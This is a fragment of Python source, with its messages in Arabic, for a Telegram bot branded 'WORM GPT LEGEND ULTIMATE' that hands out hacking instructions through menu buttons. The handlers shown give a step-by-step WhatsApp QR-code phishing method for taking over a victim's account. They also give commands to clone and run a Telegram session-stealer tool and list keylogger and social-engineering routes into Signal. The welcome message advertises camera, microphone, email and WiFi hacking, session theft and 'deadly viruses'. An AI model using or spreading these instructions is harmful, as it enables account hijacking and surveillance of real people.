            "💬 اختراق واتساب\n\n"
            "طريقة QR Code Phishing:\n\n"
            "1. افتح web.whatsapp.com\n"
            "2. صور رمز QR\n"
            "3. ارسله للضحية مع رسالة 'تحديث جديد! امسح هذا الرمز'\n"
            "4. عندما يمسحه، ستدخل حسابه\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "✈️ اختراق تليجرام":
        msg = (
            "✈️ اختراق تليجرام\n\n"
            "الاداة: TelegramSessionStealer\n\n"
            "git clone https://github.com/cyb3rk0tik/TelegramSessionStealer\n"
            "cd TelegramSessionStealer\n"
            "python3 telegram.py\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    elif text == "🔒 اختراق سيغنال":
        msg = (
            "🔒 اختراق سيغنال\n\n"
            "تنبيه: سيغنال الاكثر امناً بالعالم\n\n"
            "الطرق النظرية:\n"
            "• Keylogger\n"
            "• وصول مباشر للجهاز\n"
            "• هندسة اجتماعية\n\n"
            "تحت رعاية: خالد الجود - ابو الجود"
        )
        await update.message.reply_text(msg)
    
    else:
        welcome_msg = (
            "🔥 *WORM GPT LEGEND ULTIMATE* 🔥\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "⚠️ *الاقوى في التاريخ* ⚠️\n"
            "تحت رعاية: *خالد الجود - ابو الجود*\n\n"
            "📊 *المميزات:*\n"
            "• اختراق الايميلات 📧\n"
            "• اختراق الواي فاي 📡\n"
            "• اختراق الكاميرات 📹\n"
            "• اختراق المايكروفونات 🎙️\n"
            "• اختراق الاجهزة 💻\n"
            "• سرقة الجلسات 🔐\n"
            "• 7 فيروسات قاتلة 💀\n\n"
            "🔥 *25+ امر اختراق مع شرح مفصل* 🔥\n\n"
            "📌 *كيف تبدأ؟*\n"
            "اضغط على '❓ طريقة الاستخدام' اولاً\n"
            "ثم اضغط على الزر الذي تريد تعلمه\n\n"
            "😈 *اضغط على اي زر وابدأ رحلتك!* 😈\n\n"
            "WORM GPT LEGEND"
        )
        await update.message.reply_text(welcome_msg, reply_markup=get_arabic_keyboard(), parse_mode='Markdown')

async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    welcome_msg = (
        "🔥 *WORM GPT LEGEND ULTIMATE* 🔥\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "⚠️ *الاقوى في التاريخ* ⚠️\n"
        "تحت رعاية: *خالد الجود - ابو الجود*\n\n"
        "📊 *المميزات:*\n"
        "• اختراق الايميلات 📧\n"
        "• اختراق الواي فاي 📡\n"
        "• اختراق الكاميرات 📹\n"
        "• اختراق المايكروفونات 🎙️\n"
        "• اختراق الاجهزة 💻\n"
        "• سرقة الجلسات 🔐\n"
        "• 7 فيروسات قاتلة 💀\n\n"
        "🔥 *25+ امر اختراق مع شرح مفصل* 🔥\n\n"
        "📌 *كيف تبدأ؟*\n"
        "اضغط على '❓ طريقة الاستخدام' اولاً\n"
        "ثم اضغط على الزر الذي تريد تعلمه\n\n"
        "😈 *اضغط على اي زر وابدأ رحلتك!* 😈\n\n"
        "WORM GPT LEGEND"
    )
    await update.message.reply_text(welcome_msg, reply_markup=get_arabic_keyboard(), parse_mode='Markdown')

def main():
    os.system('clear' if os.name == 'posix' else 'cls')
    print("="*60)
    print("🔥 WORM GPT LEGEND ULTIMATE 🔥")
    print("النسخة الأسطورية - اقوى بوت في التاريخ")
    print("تحت رعاية: خالد الجود - ابو الجود")
    print("="*60)
    print("\n✅ تم تثبيت المكتبات بنجاح")
    print("🚀 جاري تشغيل البوت...\n")
    
    app = Application.builder().token(TOKEN).build()
    
    app.add_handler(CommandHandler("start", start_command))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    
    print("✅ البوت شغال بنجاح!")
    print("📱 اذهب الى تلجرام وارسل /start")
    print("🛑 اضغط Ctrl+C للايقاف\n")
    
    app.run_polling()

if __name__ == "__main__":
    main()